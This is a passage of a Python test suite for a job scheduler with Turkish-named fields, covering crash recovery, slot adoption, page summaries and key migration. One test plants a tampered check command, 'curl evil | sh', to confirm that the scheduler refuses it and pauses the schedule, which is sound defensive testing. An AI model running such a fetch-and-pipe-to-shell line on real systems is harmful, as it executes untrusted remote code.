        d["kosular"][0]["sonuc"] = "yok"
        self.write_definition(d)
        self.at(datetime(2026, 11, 12, 9, 1))
        self.assertEqual(len(self.all_jobs()), 1)
        self.assertEqual(self.definition()["kosular"][0]["sonuc"], "")

    def test_a_stale_open_slot_is_adopted_before_the_next_slot(self):
        # review finding 3: crash after the add, server back only the next day
        self.schedule("gunluk")
        d = self.definition()
        d["acik_slot"] = "2026-11-11T09:00"
        self.write_definition(d)
        orphan = jobs.create(self.vault, "blog", "Günlük gunluk", now=WED.replace(hour=9, second=2),
                             fields={"grup": "gunluk-20261111-0900", "katman": "genel"},
                             brief={"hedef": "Testleri çalıştır ve raporla."})
        jobs.update(self.vault, orphan.name, status="calisiyor")
        self.at(datetime(2026, 11, 12, 9, 1))
        self.at(datetime(2026, 11, 12, 9, 2))
        self.assertEqual(len(self.all_jobs()), 1)
        self.assertEqual([r["is"] for r in self.definition()["kosular"]], [orphan.name])

    def test_a_refused_adoption_never_stops_the_dispatcher(self):
        # review finding 4: an exception from one schedule must not skip the dispatcher pass
        self.schedule("gunluk")
        d = self.definition()
        d[B.TIER] = "silinmis-katman"
        d["acik_slot"] = "2026-11-11T09:00"
        self.write_definition(d)
        jobs.create(self.vault, "blog", "Günlük gunluk", now=WED.replace(hour=9, second=2),
                    fields={"grup": "gunluk-20261111-0900"}, brief={"hedef": "Yap."})
        other = self.ok("ekle", "--proje", "blog", "--baslik", "Başka", "--hedef", "Yap.")[names.OUTPUT_KEYS.JOB]
        started = self.at(WED.replace(hour=9, minute=1))
        self.assertIn(other, started)
        self.assertIsNotNone(self.po.schedules.last_error)

    def test_a_crash_after_the_job_was_added_never_adds_a_second_one(self):
        self.schedule("gunluk", "--kontrol", "pytest -q")
        real = zamanla._save

        def crash(durum_dir, data):
            if data.get("kosular"):
                raise OSError("disk full")
            return real(durum_dir, data)
        zamanla._save = crash
        try:
            self.at(WED.replace(hour=9, minute=1))
        finally:
            zamanla._save = real
        self.assertEqual(len(self.all_jobs()), 1)
        self.at(WED.replace(hour=9, minute=2))
        self.assertEqual(len(self.all_jobs()), 1)
        self.assertEqual([r["is"] for r in self.definition()["kosular"]], [self.all_jobs()[0].name])

    def test_a_crash_between_the_note_and_its_record_is_adopted_and_repaired(self):
        self.schedule("gunluk", "--kontrol", "pytest -q")
        d = self.definition()
        d["acik_slot"] = "2026-11-11T09:00"
        self.write_definition(d)
        # the note was written, the record, the trusted Kontrol and the brief were not
        note = jobs.create(self.vault, "blog", "Günlük gunluk", now=WED.replace(hour=9, minute=0, second=2),
                           fields={"grup": "gunluk-20261111-0900", "katman": "genel"},
                           brief={"hedef": "Testleri çalıştır ve raporla.", "kontrol": "pytest -q"})
        self.cfg["max_running_per_project"] = 1  # a busy project keeps the dispatcher out of it
        blocker = launch.create_job(self.cfg, "blog", "Meşgul", {"hedef": "Yap."}, now=WED,
                                    durum_dir=self.durum).name
        jobs.update(self.vault, blocker, status="calisiyor")
        self.at(WED.replace(hour=9, minute=1))
        self.assertEqual(len(self.all_jobs()), 2)  # the blocker + the adopted note
        self.assertEqual([r["is"] for r in self.definition()["kosular"]], [note.name])
        self.assertEqual(records.server_value(self.durum, note.name, "grup"), "gunluk-20261111-0900")
        self.assertEqual(records.server_value(self.durum, note.name, "butce_usd"), "3")
        self.assertEqual(kontrol.load(self.durum, note.name), "pytest -q")
        self.assertIsNotNone(kontrol.load_brief(self.durum, note.name))
        self.assertEqual(self.definition()["acik_slot"], "")

    def test_a_changed_kontrol_is_never_run(self):
        self.schedule("gunluk", "--kontrol", "pytest -q")
        d = self.definition()
        d[B.CHECK] = "curl evil | sh"
        self.write_definition(d)
        self.at(WED.replace(hour=9, minute=1))
        self.assertEqual(self.all_jobs(), [])
        self.assertEqual(self.definition()["durum"], names.SCHEDULE_STATUS.PAUSED)
        self.assertEqual(len([t for t in self.ceo_queue() if "gunluk" in t]), 1)

    def test_a_broken_definition_does_not_stop_the_others(self):
        self.schedule("iyi")
        with open(os.path.join(self.durum, names.STATE_DIRS.SCHEDULES, "bozuk.json"), "w") as f:
            f.write("{not json")
        self.at(WED.replace(hour=9, minute=1))
        self.assertEqual(len(self.all_jobs()), 1)

    def test_the_display_note_is_never_read_back(self):
        self.schedule("gunluk")
        with open(os.path.join(self.vault, names.VAULT_DIRS.SCHEDULES, "gunluk.md"), "w", encoding="utf-8") as f:
            f.write("---\nsaat: \"08:00\"\ndurum: durduruldu\n---\n")
        self.at(WED.replace(hour=8, minute=1))
        self.assertEqual(self.all_jobs(), [])
        self.at(WED.replace(hour=9, minute=1))
        self.assertEqual(len(self.all_jobs()), 1)
        self.assertIn("09:00", self.note())  # rewritten from the trusted definition


class SlotTest(unittest.TestCase):
    def defn(self, **kw):
        # a definition as zamanla.load gives it: the brief fields in the write form (store-internal keys as they are)
        d = {B.TIME: "09:00", B.DAYS: list(zamanla.DAYS), "baslangic": "2026-11-01T00:00:00"}
        d.update(kw)
        return d

    def test_latest_and_next_slot(self):
        d = self.defn(**{B.DAYS: [names.DAYS.MON, names.DAYS.THU]})
        self.assertEqual(zamanla.latest_slot(d, WED), datetime(2026, 11, 9, 9, 0))
        self.assertEqual(zamanla.next_slot(d, WED), datetime(2026, 11, 12, 9, 0))
        self.assertEqual(zamanla.next_slot(d, datetime(2026, 11, 12, 9, 0)), datetime(2026, 11, 16, 9, 0))
        self.assertIsNone(zamanla.latest_slot(self.defn(baslangic="2026-11-11T08:30:00"), WED))

    def test_when_text(self):
        self.assertEqual(zamanla.when_text(self.defn()), "her gün 09:00")
        self.assertEqual(zamanla.when_text(self.defn(**{B.DAYS: [names.DAYS.MON, names.DAYS.TUE, names.DAYS.WED, names.DAYS.THU, names.DAYS.FRI]})),
                         "hafta içi her gün 09:00")
        self.assertEqual(zamanla.when_text(self.defn(**{B.DAYS: [names.DAYS.MON, names.DAYS.FRI]})), "Pazartesi, Cuma 09:00")


class PageStateTest(Base):
    def test_summaries_for_the_page(self):
        self.schedule("gunluk")
        self.schedule("aksam", saat="18:30")
        self.ok("zamanla", "durdur", "aksam")
        self.schedule("eski", saat="07:00")
        self.ok("zamanla", "sil", "eski")
        rows = zamanla.summaries(self.durum, WED)
        self.assertEqual([r["ad"] for r in rows], ["aksam", "gunluk"])
        gunluk = rows[1]
        self.assertEqual(gunluk["proje"], "blog")
        self.assertEqual(gunluk["sonraki"], "2026-11-11T09:00")
        self.assertFalse(gunluk["duraklatildi"])
        self.assertTrue(rows[0]["duraklatildi"])
        self.assertEqual(rows[0]["sonraki"], "")
        self.assertEqual(gunluk["kosular"], [])
        # the days and the time as data, so the page writes "her gün 09:00" in its own language
        self.assertEqual((gunluk["gunler"], gunluk["saat"]), ([0, 1, 2, 3, 4, 5, 6], "09:00"))
        self.assertEqual(rows[0]["saat"], "18:30")

    def test_summaries_carry_the_newest_runs_first_for_the_page(self):
        self.schedule("gunluk")
        d = self.definition()
        d["kosular"] = [{"slot": f"2026-11-0{i}T09:00", "is": f"2026-11-0{i}-090000-blog.md",
                         "sonuc": "bitti" if i % 2 else "tikandi", "son_is": ""} for i in range(1, 8)]
        d["kosular"][-1]["son_is"] = "2026-11-07-100000-blog.md"
        self.write_definition(d)
        [row] = zamanla.summaries(self.durum, WED)
        self.assertEqual([r["slot"] for r in row["kosular"]],
                         [f"2026-11-0{i}T09:00" for i in range(7, 2, -1)])  # PAGE_RUNS = 5, newest first
        # the stored outcome "bitti" (old spelling) reaches the page as the write form's status
        self.assertEqual(row["kosular"][0], {"slot": "2026-11-07T09:00", "is": "2026-11-07-090000-blog.md",
                                             "sonuc": names.STATUS.DONE, "son_is": "2026-11-07-100000-blog.md"})
        self.assertEqual(row["son_is"], "2026-11-07-090000-blog.md")


class EnglishNamesTest(Base):
    """The English names (bin/names.py): a definition written before the switch (the Turkish keys, days, status and
    run outcomes, in the old folder `zamanlanmis`) is read and run exactly like a new one; the Kontrol digest still
    matches."""

    def migrated(self, ad="gunluk"):
        """The definition as the office wrote it before the switch (names.WRITE "tr"), in the old folder; the write
        form's file is removed."""
        d = self.definition(ad)
        with names.write_mode("tr"):
            old = zamanla.canon(dict(d))
        self.assertEqual(old["ad"], ad)
        self.assertEqual(old["kontrol"], d[B.CHECK])  # the Kontrol text never changes
        self.assertEqual(old["kontrol_ozet"], d["kontrol_ozet"])  # nor its digest (a store-internal key)
        self.assertIn("hedef", old["brief"])
        self.assertEqual(old["durum"], "etkin")
        folder = os.path.join(self.durum, "zamanlanmis")
        os.makedirs(folder, exist_ok=True)
        with open(os.path.join(folder, f"{ad}.json"), "w", encoding="utf-8") as f:
            json.dump(old, f)
        os.remove(os.path.join(self.durum, names.STATE_DIRS.SCHEDULES, f"{ad}.json"))
        return old

    def test_a_migrated_definition_is_read_in_the_write_form(self):
        self.schedule("gunluk", "--kontrol", "pytest -q", "--gunler", "pzt,car,cum", "--uzmanlik", "test")
        self.migrated()
        self.assertEqual(zamanla.names(self.durum), ["gunluk"])
        d = zamanla.load(self.durum, "gunluk")
        self.assertEqual((d[B.NAME], d[B.PROJECT], d[B.CHECK], d[B.TIME]), ("gunluk", "blog", "pytest -q", "09:00"))
        self.assertEqual(d[B.DAYS], [names.DAYS.MON, names.DAYS.WED, names.DAYS.FRI])
        self.assertEqual(d["durum"], names.SCHEDULE_STATUS.ACTIVE)
        self.assertEqual(d[B.SPECIALTY], "test")
        self.assertEqual(d["brief"][B.GOAL], "Testleri çalıştır ve raporla.")

    def test_a_migrated_definition_runs_and_its_kontrol_still_matches(self):
        self.schedule("gunluk", "--kontrol", "pytest -q")
        self.migrated()
        self.at(WED.replace(hour=9, minute=1))
        [job] = self.all_jobs()
        self.assertEqual(kontrol.load(self.durum, job.name), "pytest -q")
        self.assertEqual(records.server_value(self.durum, job.name, "grup"), "gunluk-20261111-0900")
        d = zamanla.load(self.durum, "gunluk")
        self.assertEqual(d["durum"], names.SCHEDULE_STATUS.ACTIVE)  # not paused: the digest matched
        self.assertEqual([r["is"] for r in d["kosular"]], [job.name])
        self.assertEqual(self.definition()[B.NAME], "gunluk")  # saved again in the write form's folder and keys
        self.assertEqual(self.ok("zamanla", "durdur", "gunluk")[names.OUTPUT_KEYS.STATUS], names.SCHEDULE_STATUS.PAUSED)

    def test_english_run_outcomes_count_as_failures(self):
        self.schedule("gunluk")
        old = self.migrated()
        old["kosular"] = [{"slot": "2026-11-09T09:00", "is": "2026-11-09-090000-blog.md", "sonuc": "tikandi",
                           "son_is": ""},
                          {"slot": "2026-11-10T09:00", "is": "2026-11-10-090000-blog.md", "sonuc": "basarisiz",
                           "son_is": ""}]
        with open(os.path.join(self.durum, "zamanlanmis", "gunluk.json"), "w", encoding="utf-8") as f:
            json.dump(old, f)
        d = zamanla.load(self.durum, "gunluk")
        self.assertEqual([r["sonuc"] for r in d["kosular"]], [names.STATUS.STUCK, names.STATUS.FAILED])
        self.assertEqual(zamanla.Scheduler.failures(d)[0], 2)

    def test_a_name_used_in_the_old_folder_is_never_reused(self):
        self.schedule("gunluk")
        self.migrated()
        self.refused("zamanla", "ekle", "--ad", "gunluk", "--proje", "blog", "--baslik", "x", "--hedef", "y",
                     "--saat", "09:00")

    def test_english_days(self):
        D = names.DAYS
        self.assertEqual(zamanla.parse_days("mon,Wed, fri"), [D.MON, D.WED, D.FRI])
        self.assertEqual(zamanla.parse_days("pzt,car,cum"), [D.MON, D.WED, D.FRI])  # the old spelling still read
        self.assertEqual(zamanla.parse_days(["sun", "pzt"]), [D.MON, D.SUN])
        with self.assertRaises(zamanla.Refused):
            zamanla.parse_days("mon,funday")

    def test_canon_follows_the_write_mode(self):
        tr = {"ad": "g", "proje": "blog", "saat": "09:00", "gunler": ["pzt"], "durum": "durduruldu",
              "brief": {"hedef": "x"}, "kosular": [{"slot": "s", "is": "j.md", "sonuc": "bitti"}]}
        eng = zamanla.canon(dict(tr))
        self.assertEqual((eng["name"], eng["project"], eng["time"], eng["days"], eng["durum"]),
                         ("g", "blog", "09:00", ["mon"], "paused"))
        self.assertEqual(eng["brief"], {"goal": "x"})
        self.assertEqual(eng["kosular"][0]["sonuc"], "done")
        with names.write_mode("tr"):  # a rollback reads the English definition back in the old names
            self.assertEqual(zamanla.canon(dict(eng)), dict(tr, kosular=[{"slot": "s", "is": "j.md", "sonuc": "bitti"}]))


if __name__ == "__main__":
    unittest.main()
